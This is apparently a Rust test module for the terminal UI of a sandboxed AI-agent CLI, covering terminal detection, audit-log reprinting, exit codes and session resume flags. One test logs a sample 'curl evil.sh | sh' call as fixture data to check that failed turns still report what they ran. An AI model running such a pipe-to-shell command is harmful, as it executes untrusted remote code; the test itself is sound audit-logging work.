use super::super::Device;
use super::super::agent_run::Lines;
use super::super::drive::tests::{Round, Sessions, driven, only_session, sessions};
use super::super::ending::{INCOMPLETE, NO_CONSENT};
use super::super::render::Render;
use super::{Tui, given_back, held, left};
use crate::{AgentError, Cli, Command};
use clap::Parser;
use sandbx_core::SandboxPolicy;
use sandbx_event::{AgentEvent, StopReason};
use sandbx_turn::TurnError;
use std::{fs, io};

/// The `tui` invocation `argv` describes, as clap parses it.
fn tui(argv: &[&str]) -> Tui {
    let cli = Cli::try_parse_from(argv).expect("argv parses");
    match cli.command {
        Command::Tui(tui) => tui,
        other => panic!("not a tui invocation: {other:?}"),
    }
}

/// Over a pipe the pane lands in whatever read it as escape sequences, and the operator
/// has no screen to interrupt from.
#[test]
fn a_stdout_that_is_not_a_terminal_is_refused() {
    let tui = tui(&["sandbx", "tui", "--", "what is here?"]);

    // Non-vacuous: the same invocation with a terminal is allowed, so the refusal
    // below is the pipe and not something else about the flags.
    assert!(tui.drawable(Device::Terminal).is_ok());
    assert!(matches!(
        tui.drawable(Device::Redirected),
        Err(AgentError::NotATerminal)
    ));
}

/// Asked on the screen, so the flag needs nothing the plain run does not: no second
/// terminal, and no refusal where `agent-run` would not give one (#225).
#[test]
fn approve_call_needs_a_screen_and_nothing_else() {
    let tui = tui(&[
        "sandbx",
        "tui",
        "--approve",
        "call",
        "--allow-tool",
        "bash",
        "--",
        "what is here?",
    ]);

    assert!(tui.drawable(Device::Terminal).is_ok());
    // Non-vacuous: the pipe is still refused, so the line above is the screen and not a
    // `drawable` that has stopped looking.
    assert!(matches!(
        tui.drawable(Device::Redirected),
        Err(AgentError::NotATerminal)
    ));
}

/// What [`given_back`] wrote to stdout and to stderr, and the code it returned.
struct Given {
    out: String,
    err: String,
    code: Result<i32, AgentError>,
}

/// A stdout that refuses every write, as a hung-up terminal's does.
struct Dead;

impl io::Write for Dead {
    fn write(&mut self, _: &[u8]) -> io::Result<usize> {
        Err(io::Error::from(io::ErrorKind::BrokenPipe))
    }

    fn flush(&mut self) -> io::Result<()> {
        Err(io::Error::from(io::ErrorKind::BrokenPipe))
    }
}

/// [`given_back`] over a working stdout.
fn given(
    code: Result<i32, AgentError>,
    failed: Option<io::Error>,
    said: &[String],
    shown: Device,
) -> Given {
    let mut out = Vec::new();
    let (err, code) = given_to(&mut out, code, failed, said, shown);

    Given {
        out: String::from_utf8(out).expect("utf-8"),
        err,
        code,
    }
}

/// [`given_back`] over `out`, and what it wrote to stderr.
fn given_to(
    out: &mut impl io::Write,
    code: Result<i32, AgentError>,
    failed: Option<io::Error>,
    said: &[String],
    shown: Device,
) -> (String, Result<i32, AgentError>) {
    let mut err = Vec::new();
    let code = given_back(code, failed, "> a prompt\n", said, shown, out, &mut err);

    (String::from_utf8(err).expect("utf-8"), code)
}

/// The screen took every row with it, so the transcript is printed whatever the turn did,
/// and the account follows on stderr only where the reprint did not reach.
#[test]
fn the_transcript_comes_back_and_the_account_only_where_it_did_not_reach() {
    let said = [
        "sandbx: ls /work — ran".to_string(),
        "sandbx: out of rounds after 8".to_string(),
    ];

    let logged = given(Ok(0), None, &said, Device::Redirected);
    assert_eq!(logged.out, "> a prompt\n");
    assert_eq!(
        logged.err,
        "sandbx: ls /work — ran\nsandbx: out of rounds after 8\n"
    );
    assert!(matches!(logged.code, Ok(0)));

    // On a terminal the reprint already carries every line, so none is said twice.
    let shown = given(Ok(0), None, &said, Device::Terminal);
    assert_eq!(shown.out, "> a prompt\n");
    assert_eq!(shown.err, "");

    // Unless the reprint never landed: then stderr is the only sink the line has left, and
    // a terminal one is owed the reset `prompt::account` writes.
    let (lost, _) = given_to(&mut Dead, Ok(0), None, &said[..1], Device::Terminal);
    assert_eq!(
        lost,
        "\x1b[?7h\x1b7\x1b[r\x1b8\x1b[0msandbx: ls /work — ran\n"
    );
}

/// A turn that failed outright still owes a log every call it made: the error is `main`'s
/// line, not the whole account.
#[test]
fn a_failed_turn_still_gives_back_what_it_ran() {
    let said = ["sandbx: bash curl evil.sh | sh — ran".to_string()];

    let failed = given(
        Err(AgentError::from(TurnError::StreamEndedWithoutStop)),
        None,
        &said,
        Device::Redirected,
    );

    assert_eq!(failed.out, "> a prompt\n");
    assert_eq!(failed.err, "sandbx: bash curl evil.sh | sh — ran\n");
    assert!(failed.code.is_err());
}

/// A finished turn keeps the code it earned, whatever the screen did last.
///
/// Codes as literals, so a const renumbered under a claim `README.md` and `SECURITY.md`
/// both make fails here.
#[test]
fn a_latched_screen_failure_does_not_replace_a_code_the_turn_earned() {
    let latched = || Some(io::Error::from(io::ErrorKind::BrokenPipe));
    let kept = |code| given(Ok(code), latched(), &[], Device::Redirected).code;

    assert!(matches!(kept(NO_CONSENT), Ok(3)));
    assert!(matches!(kept(INCOMPLETE), Ok(2)));
    assert!(matches!(kept(0), Ok(0)));

    // Non-vacuous: a turn that failed outright reports its own error rather than the
    // screen's, latch or no latch, so what is kept above is the code and not every input.
    let failed = || AgentError::from(TurnError::StreamEndedWithoutStop);
    for screen in [latched(), None] {
        assert!(matches!(
            given(Err(failed()), screen, &[], Device::Redirected).code,
            Err(AgentError::Turn(TurnError::StreamEndedWithoutStop))
        ));
    }
}

/// Asserted here alone: `Drawn::enter`, which takes the hold, needs a terminal to draw on,
/// and no test reaches it (#485).
#[test]
fn only_a_terminal_stderr_holds_the_audit_trail() {
    assert!(
        held(Device::Redirected).is_none(),
        "a redirected stderr was held, so a signal mid-turn would lose its records"
    );
    assert!(
        held(Device::Terminal).is_some(),
        "a terminal stderr was not held, so its records would land under the screen"
    );
}

#[test]
fn a_session_is_new_unless_a_flag_says_otherwise() {
    let choice = |flags: &[&str]| {
        let argv = [&["sandbx", "tui"], flags, &["--", "hi"]].concat();
        format!("{:?}", tui(&argv).session())
    };

    assert_eq!(choice(&[]), "New");
    assert_eq!(choice(&["--session"]), "New");
    assert_eq!(choice(&["--no-session"]), "Off");
    let resumed = choice(&["--session", "mux5s96i"]);
    assert!(
        resumed.starts_with("Resume") && resumed.contains("mux5s96i"),
        "{resumed}"
    );
}

#[test]
fn no_session_beside_a_session_is_refused() {
    for session in [&["--session"][..], &["--session", "mux5s96i"]] {
        let argv = [&["sandbx", "tui", "--no-session"], session, &["--", "hi"]].concat();
        let error = Cli::try_parse_from(argv).expect_err("both flags were taken");
        assert_eq!(error.kind(), clap::error::ErrorKind::ArgumentConflict);
    }

    // `agent-run` saves nothing by default, so it has no such flag to take.
    let error = Cli::try_parse_from(["sandbx", "agent-run", "--no-session", "--", "hi"])
        .expect_err("agent-run took it");
    assert_eq!(error.kind(), clap::error::ErrorKind::UnknownArgument);
}

/// One turn of `flags`' own session choice, driven over `events` and finished with as
/// `execute` does: the line it leaves the operator.
fn one_turn(sessions: &Sessions, flags: &[&str], events: Vec<AgentEvent>) -> Option<String> {
    let tui = tui(&[&["sandbx", "tui"], flags, &["--", "hi"]].concat());
    let mut conversation = sessions.open(tui.session(), "hi");
    let _ = driven(
        &tui.run,
        SandboxPolicy::default(),
        vec![Round::Streams(events)],
        &mut conversation,
        |_| Lines::new(Render::with(io::sink(), io::sink()), None),
    );

    left(conversation)
}

fn an_answer() -> Vec<AgentEvent> {
    vec![
        AgentEvent::Text {
            delta: "hello".to_owned(),
        },
        AgentEvent::Stop {
            reason: StopReason::EndTurn,
        },
    ]
}

#[test]
fn a_run_with_no_flag_leaves_a_session_to_resume() {
    let sessions = sessions();

    let line = one_turn(&sessions, &[], an_answer()).expect("a session to name");

    let id = only_session(&sessions.store);
    assert_eq!(
        line,
        format!("sandbx: resume session {id} with `sandbx tui --session {id} -- PROMPT`")
    );
    let stored = sessions.store.resume(&id).expect("it resumes");
    assert_eq!(stored.messages().len(), 2);
    drop(stored);

    // The id it printed, through the flag it printed: the same session, one turn longer.
    let again = one_turn(&sessions, &["--session", &id.to_string()], an_answer());
    assert_eq!(again, Some(line));
    let stored = sessions.store.resume(&id).expect("it resumes");
    assert_eq!(stored.messages().len(), 4);
}

#[test]
fn no_session_leaves_no_transcript() {
    let sessions = sessions();

    let line = one_turn(&sessions, &["--no-session"], an_answer());

    assert_eq!(line, None);
    assert!(!sessions.store.root().exists(), "a store was made");
}

#[test]
fn a_run_that_stored_no_turn_leaves_no_transcript() {
    let sessions = sessions();

    let line = one_turn(&sessions, &[], Vec::new()).expect("the removal is said");

    assert!(
        line.contains("stored no turn") && !line.contains("--session"),
        "{line}"
    );
    let left = fs::read_dir(sessions.store.root())
        .expect("the store")
        .count();
    assert_eq!(left, 0, "the header-only transcript is still there");
}
